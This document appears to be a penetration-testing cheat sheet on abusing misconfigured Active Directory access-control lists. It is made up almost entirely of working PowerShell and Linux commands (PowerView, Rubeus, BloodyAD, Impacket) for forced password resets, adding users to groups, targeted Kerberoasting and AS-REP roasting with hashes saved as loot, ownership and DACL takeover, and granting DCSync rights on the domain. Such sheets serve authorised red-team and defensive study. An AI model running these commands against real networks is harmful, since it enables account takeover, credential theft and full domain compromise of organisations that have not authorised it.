# Object & ACL Abuse Chains

Exploit misconfigured Discretionary Access Control Lists (DACLs) on Users, Groups, Computers, and the Domain Head.

---

## 1. Password Reset (`ForceChangePassword` / `GenericAll`)

{% tabs %}
{% tab title="Windows (AD Module)" %}
```powershell
$pw = ConvertTo-SecureString 'NewP@ss123!' -AsPlainText -Force
Set-ADAccountPassword -Identity <TARGET_USER> -Reset -NewPassword $pw
```
{% endtab %}
{% tab title="Linux (BloodyAD / NetExec)" %}
```bash
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> set password '<TARGET_USER>' 'NewP@ss123!'
```
{% endtab %}
{% endtabs %}

---

## 2. Group Membership (`AddMembers` / `GenericAll`)

{% tabs %}
{% tab title="Windows (PowerView / AD)" %}
```powershell
Add-DomainGroupMember -Identity '<GROUP>' -Members '<USER>'
# OR: Add-ADGroupMember -Identity '<GROUP>' -Members '<USER>'
```
{% endtab %}
{% tab title="Linux (BloodyAD)" %}
```bash
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> add groupMember '<GROUP>' '<USER>'
```
{% endtab %}
{% endtabs %}

---

## 3. Targeted Kerberoasting & AS-REP Roasting (`GenericWrite` on User)

{% tabs %}
{% tab title="Windows (PowerView + Rubeus)" %}
```powershell
# Targeted Kerberoasting: set SPN -> roast -> clear SPN
Set-DomainObject -Identity <TARGET_USER> -Set @{serviceprincipalname='fake/spn'}
.\Rubeus.exe kerberoast /user:<TARGET_USER> /outfile:C:\AD\Tools\loot\targeted_tgs.txt
Set-DomainObject -Identity <TARGET_USER> -Clear serviceprincipalname

# Targeted AS-REP Roasting: toggle DONT_REQ_PREAUTH (4194304)
Set-DomainObject -Identity <TARGET_USER> -XOR @{useraccountcontrol=4194304}
.\Rubeus.exe asreproast /user:<TARGET_USER> /format:hashcat /outfile:C:\AD\Tools\loot\targeted_asrep.txt
```
{% endtab %}
{% tab title="Linux (BloodyAD + Impacket)" %}
```bash
# Targeted Kerberoasting
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> set object <TARGET_USER> servicePrincipalName -v 'fake/spn'
impacket-GetUserSPNs <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP> -request-user <TARGET_USER> -outputfile targeted_tgs.txt
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> set object <TARGET_USER> servicePrincipalName
```
{% endtab %}
{% endtabs %}

---

## 4. `WriteOwner` → `WriteDacl` → `GenericAll` Chain

{% tabs %}
{% tab title="Windows (PowerView)" %}
```powershell
Set-DomainObjectOwner -TargetIdentity '<TARGET_OBJECT>' -PrincipalIdentity '<USER>'
Add-DomainObjectAcl -TargetIdentity '<TARGET_OBJECT>' -PrincipalIdentity '<USER>' -Rights All
```
{% endtab %}
{% tab title="Linux (Impacket / BloodyAD)" %}
```bash
impacket-owneredit -action write -new-owner '<USER>' -target '<TARGET_OBJECT>' -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>'
impacket-dacledit -action write -rights FullControl -principal '<USER>' -target '<TARGET_OBJECT>' -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>'
# OR with BloodyAD:
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> set owner '<TARGET_OBJECT>' '<USER>'
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> add genericAll '<TARGET_OBJECT>' '<USER>'
```
{% endtab %}
{% endtabs %}

---

## 5. Grant DCSync Rights (`WriteDacl` on Domain Head)

{% tabs %}
{% tab title="Windows (PowerView)" %}
```powershell
Add-DomainObjectAcl -TargetIdentity "<BASE_DN>" -PrincipalIdentity '<USER>' -Rights DCSync
```
{% endtab %}
{% tab title="Linux (BloodyAD / dacledit)" %}
```bash
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> add dcsync '<USER>'
```
{% endtab %}
{% endtabs %}

